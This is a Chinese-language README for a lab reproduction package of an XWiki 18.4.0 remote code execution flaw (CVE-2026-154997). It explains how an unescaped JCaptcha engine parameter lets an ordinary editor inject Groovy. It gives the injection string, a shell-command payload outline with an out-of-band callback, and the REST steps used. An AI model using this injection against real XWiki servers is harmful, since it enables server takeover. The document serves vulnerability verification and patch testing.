# xwiki-platform 18.4.0 漏洞复现交付（CVE-2026-154997）

CVE-2026-154997：XWiki Platform（XWiki Standard，捆绑 JCaptcha Application）远程代码执行。
任何有编辑权限的普通用户都可以创建扩展点 `org.xwiki.captcha.jcaptcha.engine` 的 UI 扩展
（XWiki.UIExtensionClass 对象），把恶意 engine 值写进参数；`XWiki.Captcha.JCaptcha.Administration`
页面把该值**未做 XML 转义**地拼进 `{{html clean="false"}}` 里的 `value="$engine"`，页面渲染时
Velocity 输出会被再次按 xwiki/2.1 语法解析，于是 `">{{/html}}{{async}}{{groovy}}...{{/groovy}}{{/async}}`
就能提前闭合 html 宏并以该页面内容作者（有 programming 权限）的身份执行 Groovy 宏 → 服务端命令执行。
修复（18.4.2 / XWIKI-24388，commit 49ee5c9d）把 `$engine` 与 `$currentEngine` 改为
`$escapetool.xml(...)`。

- 复现结论：**PASS**（详见 `REPORT-CVE-2026-154997.md`）
- 详细报告：`REPORT-CVE-2026-154997.md`
- PoC：`poc/cve-2026-154997.py`
- 证据：`evidence/CVE-2026-154997.pcap`（帧数/sha256 见 `evidence/SHA256SUMS` 与 `MANIFEST.json`）
- 其它候选核查：`docs/CVE-2026-154997-candidate-verification.md`
- 扩展检索：**expand 0 selected (follow-up candidate task)** —— 本轮是上一轮扩展候选的跟进复现任务，
  没有触发新的扩展检索。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-154997 | PASS | 248 | evidence/CVE-2026-154997.pcap | poc/cve-2026-154997.py | REPORT-CVE-2026-154997.md | regular user EngineAttacker (no script right) created UIX org.xwiki.captcha.jcaptcha.engine on EngineProof.JCaptchaEngineUIX via REST (scope=user); GET /bin/view/XWiki/Captcha/JCaptcha/Administration (HTTP 200) executed the injected {{groovy}} payload server-side: rendered page contains RCE-PWNED-RV-08a417fcff14d2bdef00b3cf with shell command output (uid=..gid=..) and callback CB=CB-OK-/cb-RV-08a417fcff14d2bdef00b3cf, OOB listener got ['/cb-RV-08a417fcff14d2bdef00b3cf']; baseline before UIX had no marker |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 1. 交付物与镜像

交付目录内容：

```
MANIFEST.json                  交付契约（镜像 digest、tar sha256/size、CVE 证据绑定）
REPORT-CVE-2026-154997.md      复现报告
README.md                      本文件
poc/cve-2026-154997.py         PoC（纯 Python 标准库）
evidence/CVE-2026-154997.pcap  抓包证据
evidence/SHA256SUMS / MAP.tsv  证据校验和与抓包溯源
docs/CVE-2026-154997-candidate-verification.md  其它扩展候选核查记录
*.tar                          镜像 tar（docker save 产物，不保留 .tar.sha256；校验和以 MANIFEST 为准）
```

镜像（单容器，role=repro）：基于官方 `xwiki:18.4.0` 的既有单容器配方（同容器内加装 MariaDB 10.11），
并在镜像里**预置了已完成 XWiki Standard Flavor 安装的数据库与 permanent 目录**（构建时用
nexus.xwiki.org 做过一次非交互 Distribution Wizard 安装，随后停止容器并 `docker commit`）。
因此交付镜像**首次启动约 1–2 分钟即可用，且不再依赖 nexus.xwiki.org**（离线可启动）。

- 该镜像的 **digest** 与 **tar 的 sha256 / 字节数** 均登记在 `MANIFEST.json`（`image.digest`、
  `image.tar_sha256`、`image.tar_bytes`）；不要依赖文件名或额外 `.sha256` 文件。
  本次交付值：`image.digest = sha256:348b28772687b23d3e7ab4be56925c76aff612bda293d1a441d9ab33090ae000`，
  tar = `xwiki-18.4.0-r2.tar`，2329252864 字节，
  `tar_sha256 = ae874c15c776f0dd71be59862e92567dec0e577d93c0d3137e540c1956ecc042`。
- 镜像名按内部约定为 `<镜像前缀>/xwiki:18.4.0-r2`（交付文档中不写死该前缀）；导入后自发现：

```bash
docker load -i <交付的 tar 文件>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'xwiki:18\.4\.0-r2$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应与 MANIFEST.json 的 image.digest 一致
```

## 2. 启动（一键）

```bash
docker run -d --name xwiki-probe -p 8080:8080 "$IMG"
# 等待就绪（预置了 flavor，通常 1–2 分钟；无需外网）
until curl -s -o /dev/null -w '%{http_code}' --noproxy '*' http://127.0.0.1:8080/bin/view/Main/ | grep -q 200; do sleep 5; done
```

- 容器内同时启动 MariaDB（127.0.0.1:3306，库/用户 `xwiki`/`xwiki`，root 仅 unix socket）和 XWiki
  （Tomcat 8080，ROOT 上下文，URL 无 `/xwiki` 前缀）。
- 镜像里预置的初始状态：XWiki Standard Flavor 18.4.0 已安装、匿名可访问 `/bin/view/Main/`，
  尚未有任何攻击者账号/页面（PoC 自己创建）。
- 资源：`JAVA_OPTS=-Xms512m -Xmx1400m`，整容器内存约 2.6 GB，建议给容器 ≥3 GB。
- **默认口令/危险服务声明**：本镜像仅供本地离线复现实验，启用了 `xwiki.superadminpassword=system`
  （`xwiki.cfg`）且数据库口令为弱口令 `xwiki`；`-p 8080:8080` 默认发布到宿主所有接口，
  **严禁暴露到公网或不可信网络**，实验结束请 `docker rm -f xwiki-probe`。

## 3. 验证方式

### 3.1 结构门禁 + 动态复现（交付方）

```bash
bash <kit>/scripts/clean-delivery.sh <项目根>          # 末行 CLEAN_DELIVERY: PASS
# 动态验证（需要运行中的容器，端口按实际映射；PoC 的回调监听端口用 --callback-port 指定）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-154997.py \
    --target http://127.0.0.1:18085 --cve CVE-2026-154997 \
    --capture-filter "tcp port 18085 or tcp port 18997" --update-manifest --project .
```

### 3.2 拿到 tar 的人怎么重跑（PoC 自包含）

PoC 只依赖 Python 标准库，自己完成（`--target` 默认 `http://127.0.0.1:18085`）：

1. 通过 XWiki 的注册动作创建普通账号 `XWiki.EngineAttacker`（无 script 权限），登录；
2. 以该用户身份打开 `XWiki.Captcha.JCaptcha.Administration`（基线：页面没有标记/没有回调）；
3. 通过 XWiki REST API 以该用户身份保存页面 `EngineProof.JCaptchaEngineUIX`，并用
   `POST /rest/wikis/xwiki/spaces/EngineProof/pages/JCaptchaEngineUIX/objects` 添加
   `XWiki.UIExtensionClass` 对象：`extensionPointId=org.xwiki.captcha.jcaptcha.engine`、`name=exploit`、
   `scope=user`、`parameters` 为 `type=image` + `engine="">{{/html}}{{async}}{{groovy}}...{{/groovy}}{{/async}}`
   （Groovy 载荷执行 `sh -c "id; echo RCE-MARKER-<nonce>; hostname; echo <nonce> > /tmp/xwiki-rce-<nonce>.txt"`，
   并向本机回调监听端口发一个带 nonce 的 HTTP 回调）；
4. 同一个普通用户再打开 `XWiki.Captcha.JCaptcha.Administration`（触发渲染），断言：
   - 响应 HTML 里出现载荷打印的 `RCE-PWNED-<nonce>`、`uid=..gid=..` 命令输出、回调响应
     `CB=CB-OK-/cb-<nonce>`；
   - 宿主机回调监听器真实收到 `GET /cb-<nonce>`（OOB 证明载荷自己发出了带 nonce 的 HTTP 请求）；
   - 基线（创建 UIX 前）同一页面没有这些标记；
5. 若页面把 engine 值渲染为转义后的 `value="&quot;&gt;{{/html}}...` 且没有执行，则输出
   `REPRO_VERDICT: FAIL target appears PATCHED`（同一个 PoC 用于验证修复版对照）。

```bash
python3 poc/cve-2026-154997.py --target http://127.0.0.1:8080
# 末行应为：REPRO_VERDICT: PASS ...
```

> 回调地址：载荷在容器内读 `/proc/net/route` 取默认网关（Docker 默认桥接网关上跑回调监听），
> 失败再试 `127.0.0.1`。用 `--callback-port 0` 可关掉回调监听（只用页面内标记/命令输出判定）。
> PoC 每条 HTTP 请求都带 `X-Repro-Nonce` 头（与 `REPRO_NONCE` 环境变量一致），用于 PCAP nonce 绑定。

## 4. 构建脚本（重建镜像）

构建材料在旁边的 `_build/docker/`（`clean-delivery.sh` 归档）：

- `Dockerfile`、`configure-xwiki.sh`、`start-xwiki.sh`、`build.sh`：基础单容器配方
  （官方 `xwiki:18.4.0` + 同容器 MariaDB + 非交互 Distribution Wizard 配置）。
- `build-baked.sh`：一键生成/重建本交付镜像 `<镜像前缀>/xwiki:18.4.0-r2`
  （起基础容器 → 等 Flavor 安装完成 → 停容器 → `docker commit` → 验证）。需要外网到
  `nexus.xwiki.org` 做一次 Flavor 安装（约 8–10 分钟）；交付的 tar 就是该步产物。
- `build-1842-control.sh`：构建非交付的修复版对照镜像 `<镜像前缀>/xwiki:18.4.2`（同配方 + 18.4.2 基础镜像）。

```bash
cd <项目>_build/docker
./build.sh 18.4.0          # 基础单容器镜像 <镜像前缀>/xwiki:18.4.0
./build-baked.sh 18.4.0    # 预置 Flavor 的交付镜像 <镜像前缀>/xwiki:18.4.0-r2
```

镜像相对官方 `xwiki:18.4.0` 的改动（XWiki 版本代码未改，Flavor 为 18.4.0 官方版）：

- `apt-get install mariadb-server`，由 `start-xwiki.sh` 启动同容器 MariaDB 并建库（utf8mb4_bin）/用户，
  授予 PROCESS 权限（XWiki 18.x `MySQLHibernateAdapter` 读 `information_schema.INNODB_SYS_TABLES` 需要）；
- `hibernate.cfg.xml` 的占位符指向 `127.0.0.1/xwiki`；
- `xwiki.cfg` 启用 `xwiki.superadminpassword=system`；
- `xwiki.properties` 追加：`environment.permanentDirectory=/usr/local/xwiki/data`、
  `openoffice.autoStart=false`、`distribution.job.interactive=false`、
  `distribution.defaultUI=org.xwiki.platform:xwiki-platform-distribution-flavor-mainwiki/18.4.0`；
- 交付镜像额外在构建期跑完一次 Flavor 安装（数据库 + `/usr/local/xwiki/data` 已初始化），
  运行时不再需要外网。

## 5. 已知现象与边界

- 交付镜像预置了 Flavor，重启容器秒级可用；若从 `build.sh` 的基础镜像（`xwiki:18.4.0`）起，首次启动
  仍需外网到 `nexus.xwiki.org`（6.5–10 分钟）。
- 复现链路是**服务端**代码执行：可见证据为 `XWiki.Captcha.JCaptcha.Administration` 的实际 HTTP
  响应里的命令输出/回调响应、宿主回调监听器收到的回调、容器内 `/tmp/xwiki-rce-<nonce>.txt`，以及
  PCAP；不需要浏览器。注意注入点 `">{{/html}}{{async}}{{groovy}}` 里 `{{async}}` 的 Groovy 输出是
  由浏览器加载页面后自动发起的 `/asyncrenderer/<id>?clientId=..&timeout=500&wiki=xwiki` 请求产生的
  （见 `resources/uicomponents/async/async.js`），PoC 直接复刻这第二个请求。
- 修复对照：本轮在 18.4.0 实例上按公告 workaround（把 `XWiki.Captcha.JCaptcha.Administration` 页面的
  `$engine` / `$currentEngine` 改为 `$escapetool.xml(...)`）做了同 PoC 对照，另外也构建了官方
  18.4.2 镜像做同 PoC 对照（非交付，详见报告 §5.3）。
- 其它扩展候选：3 条公告称 18.4.0-rc-1 已修复（静态核对确认 18.4.0 已含修复，未尝试复现），
  1 条（BlockNote）未尝试，见 `docs/CVE-2026-154997-candidate-verification.md`。
- 详细边界见报告 §2、§7。
